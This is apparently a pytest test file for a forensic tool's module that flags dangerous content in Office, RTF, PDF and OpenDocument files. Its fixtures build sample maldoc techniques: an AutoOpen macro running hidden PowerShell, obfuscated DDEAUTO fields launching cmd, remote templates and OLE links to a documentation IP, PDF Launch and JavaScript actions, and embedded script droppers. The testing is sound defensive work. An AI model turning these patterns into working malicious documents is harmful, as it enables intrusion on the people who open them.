from __future__ import annotations

import struct

import pytest
from documents import W, dropped, macros, ole, package, pdf, rtf_object, word, zipped

from eviforge.modules.base import Skip
from eviforge.modules.kinds import recognise_bytes
from eviforge.modules.macros import MacrosModule

pytest.importorskip("olefile")

STARTER = 'Sub AutoOpen()\n    Dim c As String\n    c = "powershell -w hidden"\n    Shell c, 0\nEnd Sub\n' + "' a comment that repeats itself\n" * 300
CALM = "Sub Greet()\n    MsgBox \"Hello\"\nEnd Sub\n"
MACRO = "contains a macro that starts other programs"


def titles(result: dict, name: str) -> list[tuple[str, str]]:
    return [(item["severity"], item["title"].removeprefix(name + " ")) for item in result["findings"]]


@pytest.mark.parametrize(("name", "content"), [
    ("old.doc", ole({"WordDocument": b"\xec\xa5" + bytes(5000), **macros({"ThisDocument": STARTER, "Module1": CALM})})),
    ("old.xls", ole({"Workbook": bytes(5000), **macros({"ThisWorkbook": STARTER, "Module1": CALM}, "_VBA_PROJECT_CUR")})),
    ("new.docm", word(word__vbaProject_bin=ole(macros({"ThisDocument": STARTER, "Module1": CALM}, "Project")))),
])
def test_macros_are_read_from_old_and_new_documents(look, name: str, content: bytes) -> None:
    result = look(MacrosModule, (name, content))
    assert {macro["name"].lower(): macro["code"] for macro in result["macros"]} == {"module1": CALM.strip(), "thisdocument" if "doc" in name else "thisworkbook": STARTER.strip()}
    assert titles(result, name) == [("high", MACRO)]
    assert "as soon as the document opens (through AutoOpen)" in result["findings"][0]["why"]


def test_macros_keep_their_own_alphabet(look) -> None:
    code = 'Sub Привет()\n    MsgBox "Счёт"\nEnd Sub'
    result = look(MacrosModule, ("счёт.doc", ole({"WordDocument": bytes(5000), **macros({"Модуль1": code}, page="cp1251")})))
    assert [macro["code"] for macro in result["macros"]] == [code]


def test_a_macro_without_its_source_is_no_empty_document(look) -> None:
    streams = macros({"ThisDocument": STARTER})
    streams["Macros/VBA/ThisDocument"] = bytes(range(40)) * 40
    assert titles(look(MacrosModule, ("a.doc", ole({"WordDocument": bytes(5000), **streams}))), "a.doc") == [("high", "has a macro without its source")]


def record(kind: int, value: bytes) -> bytes:
    return struct.pack("<HH", kind, len(value)) + value


def test_macros_in_cells_of_an_old_workbook(look) -> None:
    def sheet(name: str, kind: int) -> bytes:
        return record(0x85, struct.pack("<IBBBB", 0, 0, kind, len(name), 0) + name.encode())

    starts = record(0x18, struct.pack("<HBBHHHBBBB", 0x20, 0, 1, 0, 0, 0, 0, 0, 0, 0) + b"\0\1")
    calm = ole({"Workbook": record(0x809, bytes(16)) + sheet("Prices", 0) + sheet("Chart", 2) + record(0x0A, b"") + bytes(5000)})
    trap = ole({"Workbook": record(0x809, bytes(16)) + sheet("Prices", 0) + sheet("Hidden", 1) + starts + record(0x0A, b"") + bytes(5000)})

    assert look(MacrosModule, ("a.xls", calm))["findings"] == []
    found = look(MacrosModule, ("a.xls", trap))["findings"]
    assert [(item["title"], item["where"]) for item in found] == [("a.xls uses macros in cells", "Hidden")]
    assert "start by themselves" in found[0]["why"]


def test_a_locked_document_is_not_called_clean(look) -> None:
    locked = ole({"EncryptedPackage": bytes(5000), "EncryptionInfo": bytes(200)})
    assert recognise_bytes(locked).name == "Locked Office document"
    assert titles(look(MacrosModule, ("a.docx", locked)), "a.docx") == [("low", "is locked with a password")]
    book = ole({"Workbook": record(0x809, bytes(16)) + record(0x2F, bytes(6)) + bytes(5000)})
    assert titles(look(MacrosModule, ("a.xls", book)), "a.xls") == [("low", "is locked with a password")]


def field(*pieces: str) -> str:
    runs = "".join(f'<w:r><w:instrText xml:space="preserve">{piece}</w:instrText></w:r>' if not piece.startswith("<") else piece for piece in pieces)
    return f'<w:r><w:fldChar w:fldCharType="begin"/></w:r>{runs}<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>text</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>'


@pytest.mark.parametrize("command", [
    field(" DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe ", '"/k calc" '),
    field(" DD", "EAU", 'TO cmd "/k calc" '),
    field(' DDEAUTO ', field("QUOTE 99 109 100"), ' "/k calc"'),
    field(field("QUOTE 0x44 0x44 0x45 65 85 84 79"), ' cmd "/k calc"'),
    '<w:fldSimple w:instr="DDE cmd &quot;/k calc&quot;"/>',
])
def test_programs_started_through_dde(look, command: str) -> None:
    result = look(MacrosModule, ("a.docx", word(f"<w:p>{command}</w:p>")))
    assert titles(result, "a.docx") == [("high", "starts a program through DDE")]
    assert "cmd" in result["findings"][0]["why"] and "calc" in result["findings"][0]["why"]


def test_the_word_dde_alone_is_harmless(look) -> None:
    text = "<w:p><w:r><w:t>DDE is an old way to exchange data. DDEAUTO is its cousin.</w:t></w:r></w:p>" + f"<w:p>{field(' PAGE ')}{field(' HYPERLINK &quot;https://example.org&quot; ')}</w:p>"
    assert look(MacrosModule, ("a.docx", word(text)))["findings"] == []


def test_a_workbook_that_starts_a_program_through_dde(look) -> None:
    link = '<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>'
    result = look(MacrosModule, ("a.xlsx", zipped({"xl/workbook.xml": "<x/>", "xl/externalLinks/externalLink1.xml": link})))
    assert titles(result, "a.xlsx") == [("high", "starts a program through DDE")]


@pytest.mark.parametrize(("kind", "address", "severity"), [
    ("attachedTemplate", "https://files.example.net/a.dotm", "high"),
    ("attachedTemplate", "file:///\\\\203.0.113.7\\share\\a.dotm", "high"),
    ("oleObject", "mhtml:http://203.0.113.7/a.html!x-usc:http://203.0.113.7/a.html", "high"),
    ("image", "https://203.0.113.7/pixel.png", "medium"),
    # Every company with its own template has such a line. It stays on this computer.
    ("attachedTemplate", "file:///C:\\Users\\sam\\AppData\\Roaming\\Microsoft\\Templates\\Letter.dotx", None),
    ("hyperlink", "https://example.org/", None),
])
def test_what_a_document_fetches_from_elsewhere(look, kind: str, address: str, severity: str | None) -> None:
    result = look(MacrosModule, ("a.docx", word(links={kind: address})))
    assert titles(result, "a.docx") == ([(severity, "loads something from another computer")] if severity else [])


def test_files_inside_a_document_are_saved_and_judged(look, tmp_path) -> None:
    script = b"Set s = CreateObject(\"WScript.Shell\")\r\n"
    trap = look(MacrosModule, ("a.docx", word(word__embeddings__oleObject1_bin=ole({"\1Ole10Native": dropped("Invoice.pdf.vbs", script)}))))
    assert titles(trap, "a.docx") == [("high", "carries a program")]
    assert (tmp_path / "found" / "a.docx" / "001-Invoice.pdf.vbs").read_bytes() == script

    # A chart brings its numbers along as a workbook. That is ordinary.
    chart = look(MacrosModule, ("b.docx", word(word__embeddings__sheet1_xlsx=zipped({"xl/workbook.xml": "<x/>"}))))
    assert chart["findings"] == [] and [item["kind"] for item in chart["recovered"]] == ["Excel workbook"]


def test_rtf_traps(look) -> None:
    def seen(text: str) -> list[tuple[str, str]]:
        return titles(look(MacrosModule, ("a.rtf", (r"{\rtf1\ansi{\fonttbl{\f0 Arial;}}Hello\par " + text + "}").encode())), "a.rtf")

    link = ole({"\1Ole": bytes(20) + "http://203.0.113.7/a.hta".encode("utf-16-le") + bytes(2)}, "00000300-0000-0000-c000-000000000046")
    elsewhere = ("high", "loads something from another computer")
    assert seen("") == []
    assert seen(r"{\*\template http://203.0.113.7/a.dotm}") == [elsewhere]
    assert seen(r"{\*\template \'68\'74\'74\'70://203.0.113.7/a.dotm}") == [elsewhere]
    assert seen(r"{\*\template C:\\Templates\\letter.dot}") == []
    assert seen(rtf_object("OLE2Link", link)) == [elsewhere]
    assert seen(rtf_object("OLE2Link", link, noise=True)) == [elsewhere]
    assert seen(rtf_object("Equation.3", bytes(100), update=False)) == [("medium", "refreshes an object as soon as it opens"), ("medium", "holds a formula for the old equation editor")]
    assert seen(rtf_object("Package", package("run me.bat", b"calc\r\n"), update=False))[-1] == ("high", "carries a program")
    assert seen(r'{\field{\*\fldinst DDEAUTO cmd "/k calc"}{\fldrslt x}}') == [("high", "starts a program through DDE")]


PAGE = {2: "<</Type /Pages /Kids [3 0 R] /Count 1>>", 3: "<</Type /Page /Parent 2 0 R /MediaBox [0 0 100 100]>>"}


@pytest.mark.parametrize(("root", "more", "expected"), [
    # Most documents say which page comes first, and forms format their numbers. None of that is active.
    ("/OpenAction [3 0 R /Fit]", {}, []),
    ("/OpenAction <</S /GoTo /D [3 0 R /Fit]>>", {}, []),
    ("/AcroForm <</Fields [4 0 R]>>", {4: "<</T (sum) /AA <</F <</S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, \"\", true\\);)>>>>>>"}, []),
    ("/OpenAction <</S /JavaScript /JS (app.alert\\(1\\))>>", {}, [("medium", "contains JavaScript")]),
    ("/OpenAction 4 0 R", {4: "<</S /J#61vaScript /JS 5 0 R>>", 5: ("", b"eval(unescape('%61'))")}, [("high", "contains JavaScript")]),
    ("/Names <</JavaScript <</Names [(a) 4 0 R]>>>>", {4: "<</S /JavaScript /JS (this.exportDataObject\\({cName: 'a', nLaunch: 2}\\))>>"}, [("high", "contains JavaScript")]),
    ("/OpenAction <</S /Launch /Win <</F (cmd.exe) /P (/c calc)>>>>", {}, [("high", "starts a program")]),
    ("/OpenAction <</S /URI /URI (http://203.0.113.7/a)>>", {}, [("medium", "opens a web page by itself")]),
    ("/Names <</EmbeddedFiles <</Names [(a) 4 0 R]>>>>", {4: "<</Type /Filespec /F (invoice.exe) /EF <</F 5 0 R>>>>", 5: ("/Type /EmbeddedFile", b"MZ" + bytes(200))}, [("high", "carries a program")]),
    # Electronic invoices carry their numbers as XML.
    ("/Names <</EmbeddedFiles <</Names [(a) 4 0 R]>>>>", {4: "<</Type /Filespec /F (factur-x.xml) /EF <</F 5 0 R>>>>", 5: ("/Type /EmbeddedFile", b"<?xml version='1.0'?><a/>")}, []),
])
def test_pdf_traps(look, root: str, more: dict, expected: list) -> None:
    pytest.importorskip("pypdf")
    result = look(MacrosModule, ("a.pdf", pdf({1: f"<</Type /Catalog /Pages 2 0 R {root}>>"} | PAGE | more)))
    assert titles(result, "a.pdf") == expected


def test_libreoffice_macros_and_links(look) -> None:
    space = 'xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0"'
    kind = "application/vnd.oasis.opendocument.text"
    module = '<script:module xmlns:script="http://openoffice.org/2000/script" script:name="Module1" script:language="StarBasic">Sub Main\n  Shell("calc.exe")\nEnd Sub</script:module>'
    event = '<office:scripts><office:event-listeners><script:event-listener script:event-name="dom:load" xlink:href="vnd.sun.star.script:Standard.Module1.Main"/></office:event-listeners></office:scripts>'
    result = look(MacrosModule, ("a.odt", zipped({"mimetype": kind, "content.xml": f"<office:document-content {space}>{event}</office:document-content>", "Basic/Standard/Module1.xml": module, "Basic/Standard/script-lb.xml": "<x/>"})))
    assert titles(result, "a.odt") == [("high", MACRO)] and "as soon as the document opens" in result["findings"][0]["why"]

    remote = f'<office:document-content {space}><draw:object xlink:href="file://203.0.113.7/share/a.jpg" xlink:actuate="onLoad"/></office:document-content>'
    assert titles(look(MacrosModule, ("b.odt", zipped({"mimetype": kind, "content.xml": remote}))), "b.odt") == [("high", "loads something from another computer")]


@pytest.mark.parametrize(("name", "content"), [
    ("cut.docx", word()[:200]),
    ("cut.doc", ole({"WordDocument": bytes(5000), **macros({"ThisDocument": STARTER})})[:3000]),
    ("cut.pdf", pdf({1: "<</Type /Catalog /Pages 2 0 R>>"} | PAGE)[:60]),
    ("deep.docx", word(f"{'<w:p>' * 5000}{'</w:p>' * 5000}")),
])
def test_damaged_documents_end_in_a_sentence(look, name: str, content: bytes) -> None:
    pytest.importorskip("pypdf")
    try:
        assert look(MacrosModule, (name, content))["summary"]
    except Skip:
        pass
    except ValueError as error:
        assert "damaged" in str(error)
